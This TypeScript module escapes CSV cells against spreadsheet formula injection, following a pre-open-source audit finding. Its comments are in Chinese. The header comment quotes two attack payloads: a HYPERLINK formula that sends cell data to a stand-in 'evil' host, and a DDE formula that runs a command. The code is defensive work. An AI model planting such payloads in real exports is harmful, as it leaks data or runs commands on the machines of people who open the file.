/**
 * CSV 单元格安全处理。
 *
 * 20261114（开源前独立安全审计 H5）：Excel / WPS 打开 CSV 时会把以
 * `=` `+` `-` `@` 或制表符 / 回车开头的单元格当公式求值。报表中用户可控的
 * 姓名、备注、自定义表单值若写成 `=HYPERLINK("https://evil/?d="&A1,"详情")`
 * 或 `=cmd|' /C calc'!A0`，下载者打开文件即外带数据或执行命令。
 *
 * 加前缀单引号可强制表格软件按文本解释。前导空白/控制字符也计入判定，
 * 因为部分软件会先 trim 再判断是否为公式。
 */

/** 会触发表格软件公式求值的首字符 */
const FORMULA_TRIGGERS = new Set(['=', '+', '-', '@']);
/** 纯数字（含正负号、小数、千分位、科学计数法）不是公式，保持数值语义 */
const PURE_NUMBER_RE = /^[+-]?(?:\d+(?:,\d{3})*|\d*)(?:\.\d+)?(?:[eE][+-]?\d+)?$/;

/**
 * 对可能被当作公式的单元格值做转义；普通值与纯数字原样返回。
 *
 * 用逐字符扫描而不是带控制字符的正则：既避开 `no-control-regex` 规则，
 * 也明确覆盖「前导 NUL / 空格 / 制表符 + =」这类 trim 后才判公式的场景。
 */
export function escapeCsvFormula(value: string): string {
  let index = 0;
  while (index < value.length && value.charCodeAt(index) <= 32) {
    index += 1;
  }
  const first = value[index] || '';
  if (!FORMULA_TRIGGERS.has(first)) return value;
  if (PURE_NUMBER_RE.test(value.trim())) return value;
  return `'${value}`;
}
